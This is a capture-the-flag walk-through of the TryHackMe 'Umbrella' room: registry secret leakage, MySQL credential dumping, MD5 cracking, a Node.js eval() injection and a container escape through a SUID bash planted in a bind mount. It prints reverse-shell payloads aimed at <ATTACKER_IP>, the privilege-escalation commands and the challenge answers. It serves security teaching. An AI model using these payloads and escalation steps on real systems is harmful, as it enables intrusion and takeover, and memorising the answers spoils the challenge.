# Umbrella

![112 Umbrella](../assets/umbrella.jpg)

- **Room:** https://tryhackme.com/room/umbrella
- **Difficulty:** Medium
- **Duration:** 90 min
- **Type:** Challenge — Linux machine, container escape; DB password, user flag, and root flag
- **Creator:** Not stated on the room page
- **Official description:** "Umbrella Corp has been developing a time-tracking application. See if you can find a way in."

## Learning objectives

- Enumerate an unauthenticated Docker Registry API v2 (`/v2/_catalog`, tags, manifests).
- Extract hardcoded secrets from image config / build history (`ENV` values baked into the manifest).
- Connect to an exposed MySQL instance and dump credential tables.
- Crack unsalted MD5 hashes with John the Ripper and rockyou, then map passwords back to users.
- Recognise and exploit Node.js `eval()` on user input for authenticated remote code execution.
- Understand container-vs-host privilege boundaries and escape through a shared bind mount plus a SUID binary.

## Tools used

`nmap`, `curl`, MySQL client, John the Ripper with rockyou, SSH, `nc` listener, and a browser for the web app on port 8080.

## Diagrams

### Attack chain

```mermaid
flowchart TD
    A["Nmap: 22 SSH, 3306 MySQL,<br/>5000 Docker Registry, 8080 Node app"] --> B["Registry /v2/_catalog<br/>umbrella/timetracking"]
    B --> C["Manifest history / config blob<br/>DB_PASS leaked in ENV"]
    C --> D["MySQL root login<br/>dump users table, MD5 hashes"]
    D --> E["John + rockyou<br/>four passwords cracked"]
    E --> F["SSH claire-r<br/>user.txt"]
    E --> G["Web login on 8080<br/>eval time field = RCE"]
    G --> H["Reverse shell<br/>root inside container"]
    F --> I["~/timeTracker-src<br/>docker-compose.yml: ./logs:/logs"]
    H --> J["Container root writes SUID bash<br/>into shared /logs"]
    I --> J
    J --> K["Host: ./bash -p<br/>root shell, /root/root.txt"]
```

*Diagram: registry leak to database to cracked passwords to container RCE to bind-mount escape. Diagram created for this writeup.*

### Why the bind mount breaks the container boundary

```mermaid
flowchart LR
    subgraph Host
        U["claire-r, low privilege"] --> L["~/timeTracker-src/logs<br/>host directory"]
        L --> S["SUID root bash appears here"]
        S --> R[Host root]
    end
    subgraph Container["App container, runs as root"]
        W["/logs, bind mount"] --> L
    end
    U -.->|same files, two paths| W
```

*Diagram: `/logs` in the root-running container and `~/timeTracker-src/logs` on the host are the same directory, so container-root writes become host-root-owned files. Diagram created for this writeup.*

## Methodology

### 1. Recon

```bash
nmap -sC -sV -p- <MACHINE_IP>
```

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 3306/tcp | MySQL | 5.7.40 |
| 5000/tcp | HTTP | Docker Registry (API 2.0) |
| 8080/tcp | HTTP | Node.js (Express) time-tracking app, login posting to `/auth` |

An exposed Docker registry and an exposed database are both unusual — start with the registry.

### 2. Docker Registry enumeration — the DB password

```bash
curl http://<MACHINE_IP>:5000/v2/_catalog
# {"repositories":["umbrella/timetracking"]}

curl http://<MACHINE_IP>:5000/v2/umbrella/timetracking/tags/list
# {"name":"umbrella/timetracking","tags":["latest"]}

curl http://<MACHINE_IP>:5000/v2/umbrella/timetracking/manifests/latest
```

The manifest's `history` array contains the image config (`v1Compatibility`), including environment variables baked in at build time. The same values are in the config blob (`/v2/umbrella/timetracking/blobs/sha256:<digest>`):

```text
DB_HOST=db
DB_USER=root
DB_PASS=Ng1-f3!Pe7-e5?Nf3xe5
DB_DATABASE=timetracking
LOG_FILE=/logs/tt.log
```

**Answer — DB password: `Ng1-f3!Pe7-e5?Nf3xe5`.** Note `LOG_FILE=/logs/tt.log` for later.

### 3. MySQL dump

MySQL is reachable from outside and the root password is the one just leaked. A plain connection fails on the self-signed certificate, so disable SSL:

```bash
mysql -h <MACHINE_IP> -u root --ssl=0 -p
```

```sql
show databases;
use timetracking;
show tables;          -- users
select * from users;
```

| user | pass (MD5) | time |
|------|------------|------|
| claire-r | `2ac9cb7dc02b3c0083eb70898e549b63` | 360 |
| chris-r | `0d107d09f5bbe40cade3de5c71e9e9b7` | 420 |
| jill-v | `d5c0607301ad5d5c1528962a83992ac8` | 564 |
| barry-b | `4a04890400b5d7bac101baace5d7e994` | 47893 |

### 4. Crack the hashes

Unsalted MD5 of weak passwords falls instantly:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
echo -n <password> | md5sum   # map each cracked password back to its user
```

| user | password |
|------|----------|
| claire-r | `Password1` |
| chris-r | `letmein` |
| jill-v | `sunshine1` |
| barry-b | `sandwich` |

### 5. Foothold — SSH and the user flag

Only one pair works over SSH:

```bash
ssh claire-r@<MACHINE_IP>    # password: Password1
id                           # uid=1001(claire-r)
cat ~/user.txt
sudo -l                      # no sudo rights
```

Claire's home also contains `timeTracker-src/` — the app source, including `app.js`, `docker-compose.yml`, and a `logs/` directory. Read them; they explain the rest of the chain.

**Answer — user flag: Verify in lab** (`cat ~/user.txt` as claire-r; redacted/screenshot-only in public walkthroughs).

### 6. `eval()` RCE — root inside the container

In `app.js`, the `/time` route evaluates the submitted time value:

```js
app.post('/time', function(request, response) {
    if (request.session.loggedin && request.session.username) {
        let timeCalc = parseInt(eval(request.body.time));
        ...
    }
});
```

The UI even hints at it: *"Pro Tip: You can also use mathematical expressions, e.g. 5+4"* — submitting `5+4` adds 9 minutes, confirming server-side evaluation. Start a listener, log in to `http://<MACHINE_IP>:8080/`, and submit a reverse shell in the time field:

```bash
nc -lvnp 4444
```

```js
require('child_process').exec('bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"')
```

A detached-spawn variant avoids hanging Node's single thread:

```js
global.process.mainModule.require('child_process').spawn('bash',['-c','bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'],{detached:true,stdio:'ignore'}).unref()
```

The shell lands as **root inside the app container** — not the host, and there is no `docker` binary inside. Which cracked account logs in to the web app is inconsistent between walkthroughs (barry-b in one, claire-r in another): Verify in lab by trying `barry-b:sandwich` and `claire-r:Password1` on port 8080.

### 7. Privilege escalation — bind mount to SUID bash to host root

`docker-compose.yml` in `~/timeTracker-src` shows the app service mounting a host directory into the container:

```yaml
services:
  app:
    image: umbrella/timetracking:latest
    ports: ['8080:8080']
    volumes:
      - ./logs:/logs
```

`./logs` on the host is `/logs` in the root-running container, and claire-r can write to the host side. So container-root can plant a root-owned SUID binary where the host user can execute it:

```bash
# in the container shell:
echo 'test' > /logs/test
cp /bin/bash /logs/bash
chmod 4777 /logs/bash
```

```bash
# on the host as claire-r:
cat ~/timeTracker-src/logs/test
ls -la ~/timeTracker-src/logs/bash    # -rwsrwxrwx 1 root root ...
~/timeTracker-src/logs/bash -p
whoami                                # root
cat /root/root.txt
```

`-p` preserves the effective UID, so the SUID-root bash gives a host root shell.

**Answer — root flag: Verify in lab** (`cat /root/root.txt` from the SUID shell; redacted/screenshot-only in public walkthroughs).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the DB password? | `Ng1-f3!Pe7-e5?Nf3xe5` |
| 1 | What is the user flag? | Verify in lab — SSH as `claire-r:Password1`, then `cat ~/user.txt` |
| 1 | What is the root flag? | Verify in lab — after the SUID-bash host root shell, `cat /root/root.txt` |

Note: Verification — slug `umbrella`, Medium difficulty and 90 min duration verified against the completed-room card; description and the three questions verified against the official room page. Caveats: both flag values are redacted or screenshot-only in public walkthroughs, so they are marked Verify in lab with retrieval commands. The DB password, hashes, cracked passwords, ports, registry paths, `eval()` code, compose layout, and SUID escape agree across two independent walkthroughs. The web-login account differs between walkthroughs — Verify in lab as described in step 6. This is not the Biohazard room (which has an `umbrella_guest` SSH user); the Resident Evil naming here is theme only.

## Key takeaways

- **An unauthenticated Docker registry is a credential store.** Manifests and build history leak image config, including secrets. Require auth and TLS, and never expose `/v2/_catalog` to untrusted networks.
- **Secrets baked into image `ENV` persist in history forever.** Inject secrets at runtime from a secrets manager instead.
- **Never expose MySQL beyond the container network** — here it was reachable from anywhere, with a leaked root password.
- **Unsalted MD5 plus weak passwords crack in seconds.** Use bcrypt/argon2 and enforce a password policy.
- **`eval()` on user input is remote code execution**, however innocent the "math expressions" feature looks. Use a safe expression parser.
- **A root-running container with a host bind mount writable by a low-privilege user is a container escape.** Run containers as non-root, minimise mounts, and drop capabilities.

## Sources

- Official room: https://tryhackme.com/room/umbrella
